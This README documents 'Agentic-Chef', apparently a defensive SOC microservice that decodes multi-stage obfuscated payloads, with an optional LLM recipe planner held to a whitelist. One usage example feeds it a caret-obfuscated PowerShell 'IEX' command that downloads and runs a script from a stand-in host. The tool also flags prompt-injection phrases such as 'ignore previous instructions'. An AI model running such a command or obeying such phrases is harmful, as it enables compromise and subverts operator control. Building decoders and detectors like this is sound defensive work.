# Agentic-Chef Decoder (`chef/`) — Hybrid Neuro-Symbolic Payload Decoder

Standalone, zero-`eval`, bounded defensive microservice that automates multi-stage CyberChef decoding workflows for **any** agentic SOC (VaultSOC Tool Vault Gateway, MCP servers, SOAR playbooks, or standalone analyst triage).

## Core Design Principle
> **Never ask an LLM to decode bytes directly.** LLMs hallucinate Base64/hex/XOR characters.
> Instead, **Layer 1** solves most real SOC obfuscation deterministically in `<10 ms`, **Layer 2** optionally asks an LLM *only* for a whitelisted JSON recipe when Layer 1 stalls, and **Layer 3** executes safely with zip-bomb/ReDoS caps, CyberChef-compatible export, defanged IOCs, and mandatory `untrusted_output: true` taint warnings.

## Architecture (3 Layers)
1. **Layer 1 — Deterministic Beam Search (`0` LLM, `<10 ms`):**
   - `18` whitelisted pure transforms: `ps_extract_enc`, `base64_decode`, `base32_decode`, `base85_decode`, `utf16le_decode`, `url_decode`, `html_unescape`, `hex_decode`, `unicode_unescape`, `from_char_code`, `bat_deobfuscate`, `gunzip`, `zlib_inflate`, `raw_deflate`, `rot13`, `reverse`, `xor`, `strip_substring` — plus automatic single-byte XOR brute-force.
   - Scored by Shannon entropy delta, printable ASCII ratio, and SOC execution indicators (`powershell`, `IEX`, `http://`, `MZ`, `ELF`, etc.).
2. **Layer 2 — Optional AI Recipe Planner (JSON Whitelist Only):**
   - Disabled unless `CHEF_LLM_URL` is set (OpenAI-compatible `/chat/completions`).
   - Sends **only a 600-byte truncated sample + statistical metadata** (`length`, `entropy`, `printable_ratio`).
   - Validates every proposed step strictly against `ALLOWED_OPS` (zero `eval()`, zero `exec()`, zero shell).
3. **Layer 3 — Sandboxed Executor, IOC Defanging & Taint Contract:**
   - Hard caps: `MAX_INPUT_BYTES=256 KiB`, `MAX_OUTPUT_BYTES=256 KiB`, `MAX_DEPTH=12`, `MAX_OPS_EXPLORED=200`, soft timeout `3.0 s`.
   - Extracts defanged IOCs tagged `trust_tier: "PROVISIONAL"` (VaultSOC `N1` ready).
   - Flags indirect prompt injection (`ignore previous instructions`, `call tool.*`) and spoofed `INC\d{5,}` ticket IDs (VaultSOC `N2` ready).
   - Exports a **CyberChef-compatible recipe array** (`cyberchef_recipe`) for 1-click analyst replay.

## How to Run

### Option A — Docker (Recommended, Hardened)
```bash
cd /workspaces/SOC-BootCamp/Agentic-Chef/chef
docker build -t agentic-chef:latest .
docker run --rm -p 8030:8030 --read-only --cap-drop=ALL agentic-chef:latest
```
*(Optional Layer-2 AI Recipe Planner: add `-e CHEF_LLM_URL=https://openrouter.ai/api/v1 -e CHEF_LLM_API_KEY=<key> -e CHEF_LLM_MODEL=gpt-4o-mini`.)*

### Option B — Local Python (`uvicorn`)
```bash
cd /workspaces/SOC-BootCamp/Agentic-Chef/chef
pip install -r requirements.txt
uvicorn app.main:app --host 0.0.0.0 --port 8030
```

Interactive OpenAPI docs: `http://127.0.0.1:8030/docs`

## How to Use

### 1. Health & Available Operations
```bash
curl -s http://127.0.0.1:8030/health | python3 -m json.tool
curl -s http://127.0.0.1:8030/ops | python3 -m json.tool
```

### 2. Automatic Multi-Stage Decode (`POST /decode`)
```bash
curl -s -X POST http://127.0.0.1:8030/decode \
  -H "Content-Type: application/json" \
  -d '{"payload":"p^o^w^e^r^s^h^e^l^l^.^e^x^e -c \"I^E^X http://example.invalid/x.ps1\"","max_depth":12,"enable_ai_planner":false}' \
  | python3 -m json.tool
```

### 3. Deterministic Recipe Replay (`POST /recipe/execute`)
```bash
curl -s -X POST http://127.0.0.1:8030/recipe/execute \
  -H "Content-Type: application/json" \
  -d '{"payload":"<hex-string>","steps":[{"op":"hex_decode"},{"op":"xor","params":{"key_hex":"42"}}]}' \
  | python3 -m json.tool
```

### 4. Direct Python Library Import (Zero Server)
```python
import sys
sys.path.insert(0, "/workspaces/SOC-BootCamp/Agentic-Chef/chef")
from app.chef_engine import auto_decode

res = auto_decode("H4sI...", enable_ai_planner=False)
print(res["best_plaintext"], res["recipe"], res["extracted_iocs"], res["taint"])
```

## VaultSOC Tool Vault Gateway Integration (`read` lane)
Register as **`decode.auto_chef`** (read-only, zero credentials) and allowlist in:
- `PB-001` (email/URLs/HTML entities)
- `PB-008` (PowerShell `-enc`, LOLBins, BAT carets)
- `PB-010` (Linux encoded commands)
- `PB-012` (autonomous agentic / ARTEX obfuscated payloads)
